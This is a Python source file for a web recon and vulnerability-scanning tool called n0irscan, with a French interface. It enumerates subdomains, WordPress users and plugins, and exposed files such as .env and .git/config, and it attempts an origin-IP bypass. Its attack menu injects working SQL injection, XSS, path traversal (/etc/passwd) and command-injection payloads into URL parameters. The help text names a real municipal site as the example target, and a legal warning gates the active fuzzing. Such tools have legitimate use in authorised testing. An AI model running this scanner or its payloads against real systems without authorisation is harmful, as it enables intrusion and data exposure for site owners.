#!/usr/bin/env python3

import sys, os, re, json, time, socket, threading, concurrent.futures, random, io
from urllib.parse import urljoin, urlparse, parse_qs, quote, urlencode, urlunparse
import requests
requests.packages.urllib3.disable_warnings()

if os.name == "nt":
    try:
        sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding="utf-8", errors="replace")
        sys.stderr = io.TextIOWrapper(sys.stderr.buffer, encoding="utf-8", errors="replace")
    except Exception:
        pass

class C:
    R="\033[0m"; B="\033[1m"; D="\033[2m"
    RED="\033[91m"; GRN="\033[92m"; YEL="\033[93m"
    BLU="\033[94m"; MAG="\033[95m"; CYN="\033[96m"; WHT="\033[97m"

def clear(): os.system("cls" if os.name=="nt" else "clear")

LOGO = r"""
   ███╗   ██╗ ██████╗ ██╗██████╗ ███████╗ ██████╗ █████╗ ███╗   ██╗
   ████╗  ██║██╔═████╗██║██╔══██╗██╔════╝██╔════╝██╔══██╗████╗  ██║
   ██╔██╗ ██║██║██╔██║██║██████╔╝███████╗██║     ███████║██╔██╗ ██║
   ██║╚██╗██║████╔╝██║██║██╔══██╗╚════██║██║     ██╔══██║██║╚██╗██║
   ██║ ╚████║╚██████╔╝██║██║  ██║███████║╚██████╗██║  ██║██║ ╚████║
   ╚═╝  ╚═══╝ ╚═════╝ ╚═╝╚═╝  ╚═╝╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝
"""

CFG_FILE = "n0irscan.cfg"
REPORTS_DIR = "reports"

def typewriter(text, delay=0.004, color=C.CYN):
    for ch in text:
        sys.stdout.write(color + ch + C.R)
        sys.stdout.flush()
        time.sleep(delay)
    print()

def load_cfg():
    if os.path.exists(CFG_FILE):
        try:
            with open(CFG_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            pass
    return {}

def save_cfg(cfg):
    with open(CFG_FILE, "w", encoding="utf-8") as f:
        json.dump(cfg, f, indent=2)

def ensure_reports_dir():
    if not os.path.isdir(REPORTS_DIR):
        os.makedirs(REPORTS_DIR, exist_ok=True)
    return REPORTS_DIR

def boot_sequence():
    clear()
    print(C.RED + LOGO + C.R)
    print(C.D + " " * 20 + "web recon & vulnerability toolkit" + C.R)
    print(C.D + " " * 20 + "v1.7  ·  build 2026.12" + C.R)
    print()

    steps = [
        ("loading core modules", C.GRN),
        ("mounting wordlists", C.GRN),
        ("initializing thread pool", C.GRN),
        ("calibrating cloudflare bypass", C.YEL),
        ("spawning dns resolver", C.GRN),
        ("compiling payload matrix", C.GRN),
        ("linking crt.sh feed", C.CYN),
        ("arming wordpress scanner", C.CYN),
        ("arming injection engine", C.RED),
        ("arming scanners", C.RED),
    ]

    bar_len = 40
    for label, col in steps:
        sys.stdout.write(C.D + f"  [*] {label:<32}" + C.R)
        for i in range(bar_len + 1):
            filled = "█" * i
            empty  = "░" * (bar_len - i)
            pct = int(i / bar_len * 100)
            sys.stdout.write(f"\r  {C.D}[*] {label:<32}{C.R} {col}{filled}{C.D}{empty}{C.R} {C.WHT}{pct:3d}%{C.R}")
            sys.stdout.flush()
            time.sleep(0.006 + random.random() * 0.008)
        print(f"  {C.GRN}OK{C.R}")

    print()
    typewriter("  all systems ready.", 0.02, C.GRN)
    time.sleep(0.3)

class Log:
    lock = threading.Lock()
    def _p(self, tag, msg, col):
        with self.lock:
            print(f"  {col}[{tag}]{C.R} {msg}")
    def ok(self, m):   self._p("+", m, C.GRN)
    def info(self, m): self._p("*", m, C.CYN)
    def warn(self, m): self._p("!", m, C.YEL)
    def err(self, m):  self._p("-", m, C.RED)
    def hit(self, m):  self._p("$", m, C.MAG)

L = Log()

def section(title):
    print()
    print(f"  {C.MAG}╺━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╸{C.R}")
    print(f"  {C.MAG}┃{C.R} {C.B}{C.WHT}{title.upper()}{C.R}")
    print(f"  {C.MAG}╺━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╸{C.R}")

def norm(u):
    if not u.startswith(("http://", "https://")):
        u = "https://" + u
    return u.rstrip("/")

def show_help():
    clear()
    print(C.RED + LOGO + C.R)
    print()
    print(f"  {C.B}{C.WHT}n0irscan — aide{C.R}")
    print(f"  {C.MAG}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{C.R}")
    print()
    print(f"  {C.CYN}usage:{C.R} python n0irscan.py [option]")
    print()
    print(f"  {C.B}options:{C.R}")
    print(f"    {C.GRN}--help, -h, help{C.R}     affiche cette aide")
    print(f"    {C.GRN}--target <url>{C.R}       scanne cette url directement, sans menu")
    print(f"    {C.GRN}--pseudo <name>{C.R}      definit le pseudo sans demander")
    print(f"    {C.GRN}--reset-pseudo{C.R}       efface le pseudo sauvegarde")
    print()
    print(f"  {C.B}sans option:{C.R} lance le menu interactif (pseudo + url)")
    print()
    print(f"  {C.B}exemples:{C.R}")
    print(f"    {C.D}python n0irscan.py --target https://www.mennecy.fr{C.R}")
    print(f"    {C.D}python n0irscan.py --target mennecy.fr --pseudo verse{C.R}")
    print(f"    {C.D}python n0irscan.py --reset-pseudo{C.R}")
    print()
    print(f"  {C.B}fichiers:{C.R}")
    print(f"    {C.D}n0irscan.cfg                        pseudo sauvegarde{C.R}")
    print(f"    {C.D}reports/<site>_n0irscan_report.json  rapport par cible{C.R}")
    print()
    print(f"  {C.B}modules passifs:{C.R} recon, fingerprint, subdomain enum, discovery,")
    print(f"                  injection probe, origin ip bypass, wordpress deep scan")
    print(f"  {C.B}modules actifs (menu d'attaque) :{C.R} fuzzing sqli/xss/lfi/rce")
    print()
    input(f"  {C.D}entree pour revenir...{C.R}")

def setup_or_welcome(cfg):
    if cfg.get("pseudo"):
        clear()
        print(C.RED + LOGO + C.R)
        print()
        typewriter(f"  bienvenue {cfg['pseudo']}", 0.03, C.CYN)
        time.sleep(0.4)
        return cfg

    clear()
    print(C.RED + LOGO + C.R)
    print()
    print(f"  {C.D}premiere utilisation — choisis un pseudo{C.R}\n")
    while True:
        try:
            pseudo = input(f"  {C.MAG}pseudo>{C.R} ").strip()
        except (EOFError, KeyboardInterrupt):
            print(); sys.exit(0)
        if pseudo:
            cfg["pseudo"] = pseudo
            save_cfg(cfg)
            print()
            typewriter(f"  bienvenue {pseudo}", 0.03, C.CYN)
            time.sleep(0.4)
            return cfg
        print(f"  {C.RED}pseudo vide, recommence{C.R}")

def pick_target():
    print()
    print(f"  {C.D}entre une url a scanner (ou 'q' pour quitter){C.R}\n")
    while True:
        try:
            u = input(f"  {C.MAG}url>{C.R} ").strip()
        except (EOFError, KeyboardInterrupt):
            print(); sys.exit(0)
        if u.lower() in ("q", "quit", "exit"):
            sys.exit(0)
        if u:
            return norm(u)
        print(f"  {C.RED}url vide{C.R}")

UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
]

def sess():
    s = requests.Session()
    s.headers.update({"User-Agent": random.choice(UA_POOL), "Accept": "*/*"})
    return s

PATHS = [
    "/robots.txt","/sitemap.xml","/.git/config","/.git/HEAD","/.env",
    "/.svn/entries","/config.php.bak","/backup.zip","/db.sql",
    "/admin","/admin/login","/administrator","/login","/wp-login.php",
    "/wp-admin","/wp-json/wp/v2/users","/xmlrpc.php","/wp-config.php.bak",
    "/api","/api/v1","/api/v2","/graphql","/swagger.json","/openapi.json",
    "/phpinfo.php","/info.php","/test.php","/debug","/server-status",
    "/actuator","/actuator/env","/console","/.well-known/security.txt",
    "/crossdomain.xml","/uploads/","/files/","/backup/","/tmp/",
    "/vendor/","/composer.json","/package.json","/.htaccess","/.DS_Store",
    "/readme.html","/license.txt","/wp-config.php","/wp-cron.php",
    "/?rest_route=/wp/v2/users","/?author=1","/?author=2","/?author=3",
    "/wp-json/","/wp-json/wp/v2/posts","/wp-json/wp/v2/pages",
    "/wp-json/wp/v2/media","/wp-json/wp/v2/categories",
    "/wp-json/wc/store/products","/wp-json/wc/store/cart",
    "/wp-content/plugins/","/wp-content/themes/",
    "/wp-content/debug.log","/wp-content/uploads/",
    "/wp-includes/version.php",
]

SEC_HEADERS = ["Strict-Transport-Security","Content-Security-Policy",
               "X-Frame-Options","X-Content-Type-Options",
               "Referrer-Policy","Permissions-Policy"]

TECH_SIGS = [
    (r"wp-content|wp-includes", "WordPress"),
    (r"Drupal\.settings", "Drupal"),
    (r"Joomla", "Joomla"),
    (r"__NEXT_DATA__|_next/", "Next.js"),
    (r"csrf-token|Laravel", "Laravel"),
    (r"ng-version", "Angular"),
    (r"X-Powered-By.*PHP", "PHP"),
    (r"X-Powered-By.*ASP\.NET", "ASP.NET"),
    (r"X-Powered-By.*Express", "Express"),
    (r"cloudflare", "Cloudflare"),
    (r"nginx", "Nginx"),
    (r"apache", "Apache"),
    (r"shopify", "Shopify"),
    (r"wix\.com", "Wix"),
]

WP_PLUGIN_READMES = [
    ("woocommerce", "WooCommerce"),
    ("wordpress-seo", "Yoast SEO"),
    ("the-events-calendar", "The Events Calendar"),
    ("social-warfare", "Social Warfare"),
    ("w3-total-cache", "W3 Total Cache"),
    ("wpforms-lite", "WPForms"),
    ("mailpoet", "MailPoet"),
    ("filebird", "FileBird"),
    ("publishpress-future", "PublishPress Future"),
    ("matomo", "Matomo"),
]

SENSITIVE_REST = [
    "/wp-json/yoast/v1/configuration/check_capability?user_id=1",
    "/wp-json/yoast/v1/file_size?url=http://127.0.0.1/",
    "/wp-json/wp/v2/users?per_page=100",
    "/wp-json/wc/store/products?per_page=100",
    "/wp-json/wc/store/cart",
    "/wp-json/tribe/events/v1/events?per_page=100",
    "/wp-json/tribe/events/v1/venues?per_page=100",
    "/wp-json/tribe/events/v1/organizers?per_page=100",
]

def report_filename(base):
    host = urlparse(base).netloc.split(":")[0]
    host = host.replace("www.", "")
    safe = re.sub(r"[^a-zA-Z0-9._-]", "_", host)
    ensure_reports_dir()
    return os.path.join(REPORTS_DIR, f"{safe}_n0irscan_report.json")

def recon(base):
    section("recon")
    host = urlparse(base).netloc.split(":")[0]
    try:
        ip = socket.gethostbyname(host)
        L.ok(f"host {host} -> {ip}")
    except socket.gaierror:
        L.err("dns fail"); return None
    s = sess()
    try:
        r = s.get(base, timeout=12, verify=False, allow_redirects=True)
    except requests.RequestException as e:
        L.err(f"connect fail: {e}"); return None
    L.ok(f"HTTP {r.status_code} · {len(r.content)}b · {r.url}")
    return r

def fingerprint(resp):
    section("fingerprint")
    blob = resp.text + "\n" + "\n".join(f"{k}: {v}" for k, v in resp.headers.items())
    techs = []
    for sig, name in TECH_SIGS:
        if re.search(sig, blob, re.I):
            techs.append(name); L.ok(f"tech: {name}")
    if not techs: L.warn("no tech identified")
    missing = [h for h in SEC_HEADERS if h not in resp.headers]
    if missing: L.warn("missing headers: " + ", ".join(missing))
    return techs

def subdomains(host):
    section("subdomain enum · crt.sh")
    subs = set()
    try:
        r = requests.get(f"https://crt.sh/?q=%25.{host}&output=json", timeout=20)
        if r.status_code == 200:
            for e in r.json():
                for n in e.get("name_value","").split("\n"):
                    n = n.strip().lstrip("*.").lower()
                    if n.endswith(host) and n != host:
                        subs.add(n)
    except Exception as e:
        L.err(f"crt.sh fail: {e}")
    for s in sorted(subs): L.hit(s)
    if not subs: L.warn("no subdomains found")
    return sorted(subs)

def probe_path(base, path):
    try:
        r = requests.get(base + path, timeout=8, verify=False, allow_redirects=False,
                         headers={"User-Agent": random.choice(UA_POOL)})
        if r.status_code in (200,301,302,401,403,500):
            return (path, r.status_code, len(r.content))
    except requests.RequestException:
        pass
    return None

def wp_read_json(base, path, sess_obj=None):
    try:
        s = sess_obj or sess()
        r = s.get(base + path, timeout=15, verify=False)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None

def wp_core_version(base, sess_obj):
    section("wordpress core version")
    ver = None
    for p in ["/wp-includes/version.php", "/readme.html", "/license.txt"]:
        try:
            r = sess_obj.get(base + p, timeout=10, verify=False)
            if r.status_code == 200:
                m = re.search(r"Version\s+([\d\.]+)", r.text)
                if m:
                    ver = m.group(1)
                    L.ok(f"WordPress core {ver}")
                    return ver
                m = re.search(r"wp_version\s*=\s*['\"]([\d\.]+)['\"]", r.text)
                if m:
                    ver = m.group(1)
                    L.ok(f"WordPress core {ver}")
                    return ver
        except requests.RequestException:
            pass
    if not ver:
        L.warn("core version not exposed")
    return ver

def wp_rest_namespaces(base, sess_obj):
    section("wordpress rest namespaces")
    data = wp_read_json(base, "/wp-json/", sess_obj)
    if not data:
        L.warn("wp-json not accessible")
        return []
    ns = data.get("namespaces", [])
    for n in ns:
        L.hit(n)
    return ns

def wp_users_enum(base, sess_obj):
    section("wordpress user enumeration")
    users = []
    data = wp_read_json(base, "/wp-json/wp/v2/users?per_page=100", sess_obj)
    if data:
        for u in data:
            L.hit(f"user {u.get('id')} · {u.get('slug')} · {u.get('name')}")
            users.append({"id": u.get("id"), "slug": u.get("slug"), "name": u.get("name")})
        if users:
            return users
    for i in range(1, 6):
        try:
            r = sess_obj.get(f"{base}/?author={i}", timeout=10, verify=False, allow_redirects=True)
            final = r.url
            m = re.search(r"/author/([^/]+)/", final)
            if m:
                slug = m.group(1)
                if not any(u["slug"] == slug for u in users):
                    L.hit(f"user (via redirect) · {slug}")
                    users.append({"id": i, "slug": slug, "name": slug})
        except requests.RequestException:
            pass
    if not users:
        L.warn("no users enumerated")
    return users

def wp_plugin_versions(base, sess_obj):
    section("wordpress plugin versions")
    found = {}
    for slug, name in WP_PLUGIN_READMES:
        url = f"{base}/wp-content/plugins/{slug}/readme.txt"
        try:
            r = sess_obj.get(url, timeout=10, verify=False)
            if r.status_code == 200 and "Stable tag" in r.text:
                m = re.search(r"Stable tag:\s*([\w\.\-]+)", r.text)
                ver = m.group(1) if m else "?"
                found[name] = ver
                L.ok(f"{name} {ver}")
        except requests.RequestException:
            pass
    if not found:
        L.warn("no plugin version exposed via readme.txt")
    return found

def wp_sensitive_endpoints(base, sess_obj):
    section("wordpress sensitive endpoints")
    findings = []
    for path in SENSITIVE_REST:
        try:
            r = sess_obj.get(base + path, timeout=12, verify=False, allow_redirects=False)
            code = r.status_code
            size = len(r.content)
            if code == 200 and size > 2:
                body = r.text[:200]
                if "rest_no_route" in body or "rest_forbidden" in body or "Unauthorized" in body:
                    L.warn(f"{code} {path} (auth required)")
                else:
                    L.hit(f"{code} {path} ({size}b)")
                    findings.append({"path": path, "code": code, "size": size})
            elif code in (401, 403):
                L.info(f"{code} {path}")
        except requests.RequestException:
            pass
    return findings

def wp_deep_scan(base, sess_obj):
    section("wordpress deep scan")
    wp = {}
    wp["core_version"] = wp_core_version(base, sess_obj)
    wp["namespaces"] = wp_rest_namespaces(base, sess_obj)
    wp["users"] = wp_users_enum(base, sess_obj)
    wp["plugins"] = wp_plugin_versions(base, sess_obj)
    wp["sensitive"] = wp_sensitive_endpoints(base, sess_obj)
    return wp

def discover(base):
    section(f"discovery · {len(PATHS)} paths")
    hits = []
    s_obj = sess()
    with concurrent.futures.ThreadPoolExecutor(max_workers=25) as ex:
        futs = {ex.submit(probe_path, base, p): p for p in PATHS}
        for res in concurrent.futures.as_completed(futs):
            r = res.result()
            if r:
                p, code, size = r
                if code == 200: L.ok(f"200 {p} ({size}b)")
                elif code in (401,403): L.warn(f"{code} {p} (protected)")
                else: L.info(f"{code} {p}")
                hits.append({"path":p,"code":code,"size":size})

    is_wp = any(
        "wp-json" in h["path"] and h["code"] == 200
        for h in hits
    ) or any(
        "wp-login" in h["path"] and h["code"] == 200
        for h in hits
    )

    wp_data = None
    if is_wp:
        L.ok("WordPress detected — launching deep scan")
        wp_data = wp_deep_scan(base, s_obj)

    return hits, wp_data

def test_params(base, resp):
    section("injection probe")
    parsed = urlparse(base); params = parse_qs(parsed.query)
    if not params:
        links = re.findall(r'href="([^"]+\?[^"]+)"', resp.text)
        if links:
            t = urljoin(base, links[0]); params = parse_qs(urlparse(t).query)
            L.info(f"params from link: {list(params.keys())}")
    if not params:
        L.warn("no params to test"); return []

    findings = []
    payloads = {"xss":"<script>alert(1)</script>", "sqli":"'", "sqli_union":"' UNION SELECT NULL-- -"}
    for pname, vals in params.items():
        for kind, payload in payloads.items():
            url = base.replace(f"{pname}={vals[0]}", f"{pname}={quote(payload)}")
            try:
                r = requests.get(url, timeout=8, verify=False,
                                 headers={"User-Agent": random.choice(UA_POOL)})
                if kind=="xss" and payload in r.text:
                    L.hit(f"XSS reflected · {pname}"); findings.append({"type":"xss","param":pname})
                if kind.startswith("sqli"):
                    errs = ["SQL syntax","mysql_fetch","ORA-","SQLite","PostgreSQL","Unclosed quotation"]
                    if any(e in r.text for e in errs):
                        L.hit(f"SQLi error · {pname}"); findings.append({"type":"sqli","param":pname})
            except requests.RequestException:
                continue
    return findings

def origin_probe(base):
    section("origin ip bypass")
    host = urlparse(base).netloc.split(":")[0]
    candidates = set()
    try:
        for fam, _, _, _, addr in socket.getaddrinfo(host, None):
            candidates.add(addr[0])
    except Exception: pass
    found = []
    for ip in candidates:
        try:
            r = requests.get(f"https://{ip}", headers={"Host": host}, timeout=6,
                             verify=False, allow_redirects=False)
            server = r.headers.get("Server","?")
            L.info(f"{ip} -> {r.status_code} server={server}")
            if "cloudflare" not in server.lower():
                L.hit(f"possible origin: {ip}"); found.append(ip)
        except requests.RequestException:
            pass
    if not found: L.warn("no origin bypass candidate")
    return found

PAYLOADS = {
    "SQLI": ["'", "\"", "' OR 1=1 --", "1' ORDER BY 1--+", "admin' --"],
    "XSS": ["<script>alert(1)</script>", "\"><script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg/onload=alert(1)>"],
    "LFI": ["../../../../etc/passwd", "php://filter/convert.base64-encode/resource=index.php", "C:\\Windows\\win.ini"],
    "RCE": ["; id", "| id", "`id`", "$(id)"]
}

ERROR_SIGS = {
    "SQLI": ["SQL syntax", "mysql_fetch", "ORA-", "PostgreSQL", "SQLite", "Unclosed quotation mark"],
    "LFI": ["root:x:0:0", "[extensions]", "[fonts]"],
    "RCE": ["uid=", "gid=", "www-data", "nt authority"]
}

def show_legal_warning():
    clear()
    print(C.RED + LOGO + C.R)
    print()
    print(f"  {C.RED}╔══════════════════════════════════════════════════════════════╗{C.R}")
    print(f"  {C.RED}║{C.R} {C.B}{C.WHT}                   ATTENTION - AVERTISSEMENT                     {C.R} {C.RED}║{C.R}")
    print(f"  {C.RED}╠══════════════════════════════════════════════════════════════╣{C.R}")
    print(f"  {C.RED}║{C.R} L'injection de payloads (SQLi, XSS, LFI, RCE) est un acte    {C.R} {C.RED}║{C.R}")
    print(f"  {C.RED}║{C.R} ACTIF et illégal sans autorisation écrite.                    {C.R} {C.RED}║{C.R}")
    print(f"  {C.RED}║{C.R}                                                              {C.R} {C.RED}║{C.R}")
    print(f"  {C.RED}║{C.R} En France, l'article 323-1 du Code pénal punit l'accès       {C.R} {C.RED}║{C.R}")
    print(f"  {C.RED}║{C.R} frauduleux de 3 ans d'emprisonnement et 100 000 € d'amende.  {C.R} {C.RED}║{C.R}")
    print(f"  {C.RED}║{C.R}                                                              {C.R} {C.RED}║{C.R}")
    print(f"  {C.RED}║{C.R} UTILISEZ CE MENU UNIQUEMENT SUR :                           {C.R} {C.RED}║{C.R}")
    print(f"  {C.RED}║{C.R}   - des cibles pour lesquelles vous avez une autorisation    {C.R} {C.RED}║{C.R}")
    print(f"  {C.RED}║{C.R}   - vos propres labs (DVWA, TryHackMe, HackTheBox)           {C.R} {C.RED}║{C.R}")
    print(f"  {C.RED}║{C.R}                                                              {C.R} {C.RED}║{C.R}")
    print(f"  {C.RED}║{C.R} L'utilisateur est seul responsable de ses actes.            {C.R} {C.RED}║{C.R}")
    print(f"  {C.RED}╚══════════════════════════════════════════════════════════════╝{C.R}")
    print()
    ans = input(f"  {C.YEL}Tapez 'ACCEPTE' pour continuer, ou Entrée pour annuler >{C.R} ").strip()
    return ans.upper() == "ACCEPTE"

def fuzz_url(base_url, sess_obj):
    section(f"fuzzing - injection active sur {base_url}")
    params = parse_qs(urlparse(base_url).query)
    if not params:
        L.warn("Aucun paramètre GET trouvé dans l'URL. Exemple: http://site.com/page.php?id=1")
        return []

    vulns = []
    for param in params.keys():
        L.info(f"Test du paramètre : {param}")
        for atype, plist in PAYLOADS.items():
            for payload in plist:
                u = urlparse(base_url)
                q = parse_qs(u.query)
                q[param] = [payload]
                target = urlunparse((u.scheme, u.netloc, u.path, u.params, urlencode(q, doseq=True), u.fragment))
                
                try:
                    r = sess_obj.get(target, timeout=10, verify=False)
                    if atype in ERROR_SIGS:
                        for sig in ERROR_SIGS[atype]:
                            if sig.lower() in r.text.lower():
                                L.hit(f"[{atype}] VULN ! Payload: {payload} (signature: {sig})")
                                vulns.append({"type": atype, "param": param, "payload": payload, "url": target})
                                break
                    if atype == "XSS" and payload in r.text:
                        L.hit(f"[XSS] REFLET ! Payload: {payload}")
                        vulns.append({"type": "XSS", "param": param, "payload": payload, "url": target})
                except requests.RequestException:
                    pass
    return vulns

def attack_menu(base):
    if not show_legal_warning():
        L.warn("Annulé. Retour au menu principal.")
        return

    section("menu d'attaque")
    print(f"  {C.D}Cible actuelle : {C.CYN}{base}{C.R}")
    print(f"  {C.D}Le fuzzer va injecter des payloads dans les paramètres GET.{C.R}")
    print(f"  {C.D}Exemple d'URL à fournir : http://site.com/page.php?id=1{C.R}\n")

    while True:
        try:
            u = input(f"  {C.MAG}url cible (ou 'q' pour quitter)>{C.R} ").strip()
        except (EOFError, KeyboardInterrupt):
            print(); return
        if u.lower() in ("q", "quit"):
            return
        if not u:
            continue
        target = norm(u)
        res = fuzz_url(target, sess())
        if res:
            fn = report_filename(target).replace("_report.json", "_attack.json")
            with open(fn, "w", encoding="utf-8") as f:
                json.dump({"target": target, "vulns": res}, f, indent=2, ensure_ascii=False)
            L.ok(f"Rapport d'attaque sauvegardé : {fn}")
        else:
            L.info("Aucune vulnérabilité détectée sur cette URL.")
        print()

def main():
    args = sys.argv[1:]

    if any(a in ("--help", "-h", "help") for a in args):
        show_help()
        return

    if "--reset-pseudo" in args:
        if os.path.exists(CFG_FILE):
            os.remove(CFG_FILE)
            print(f"  {C.GRN}pseudo efface.{C.R}")
        else:
            print(f"  {C.YEL}aucun pseudo sauvegarde.{C.R}")
        return

    forced_target = None
    forced_pseudo = None
    i = 0
    while i < len(args):
        if args[i] == "--target" and i + 1 < len(args):
            forced_target = norm(args[i + 1]); i += 2
        elif args[i] == "--pseudo" and i + 1 < len(args):
            forced_pseudo = args[i + 1]; i += 2
        else:
            i += 1

    boot_sequence()
    cfg = load_cfg()

    if forced_pseudo:
        cfg["pseudo"] = forced_pseudo
        save_cfg(cfg)

    if not cfg.get("pseudo"):
        setup_or_welcome(cfg)
    else:
        clear()
        print(C.RED + LOGO + C.R)
        print()
        typewriter(f"  bienvenue {cfg['pseudo']}", 0.03, C.CYN)
        time.sleep(0.4)

    base = forced_target if forced_target else pick_target()
    host = urlparse(base).netloc.split(":")[0]
    print(f"\n  {C.B}target:{C.R} {C.CYN}{base}{C.R}\n")

    t0 = time.time()
    resp = recon(base)
    if not resp:
        L.err("abort")
        return

    techs = fingerprint(resp)
    subs  = subdomains(host)
    hits, wp_data = discover(base)
    vulns = test_params(base, resp)
    orig  = origin_probe(base)

    section("report")
    report = {
        "target": base,
        "techs": techs,
        "subdomains": subs,
        "paths": hits,
        "vulns": vulns,
        "origin_candidates": orig,
        "elapsed": round(time.time() - t0, 2),
    }
    if wp_data:
        report["wordpress"] = wp_data

    fn = report_filename(base)
    with open(fn,"w", encoding="utf-8") as f: json.dump(report,f,indent=2,ensure_ascii=False)
    L.ok(f"saved: {fn}")
    summary = f"{len(techs)} tech · {len(subs)} subs · {len(hits)} paths · {len(vulns)} vulns"
    if wp_data:
        summary += f" · WP core={wp_data.get('core_version')} · {len(wp_data.get('users',[]))} users · {len(wp_data.get('plugins',{}))} plugins"
    L.ok(summary + f" · {report['elapsed']}s")
    print()

    print(f"  {C.RED}╺━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╸{C.R}")
    print(f"  {C.RED}┃{C.R} {C.B}{C.WHT}ATTACK MENU{C.R}")
    print(f"  {C.RED}╺━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╸{C.R}")
    choice = input(f"\n  {C.YEL}Veux-tu acceder au menu d'attaque (fuzzing/injection) ? [o/N] >{C.R} ").strip().lower()
    
    if choice == "o":
        attack_menu(base)
    else:
        L.info("Menu d'attaque ignoré.")
        print()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n  {C.YEL}interrupted.{C.R}\n")
    except Exception as e:
        print(f"\n  {C.RED}error: {e}{C.R}\n")
    finally:
        if os.name == "nt" and not any(a in ("--help","-h","help","--reset-pseudo") for a in sys.argv[1:]):
            input(f"  {C.D}appuie sur entree pour fermer...{C.R}")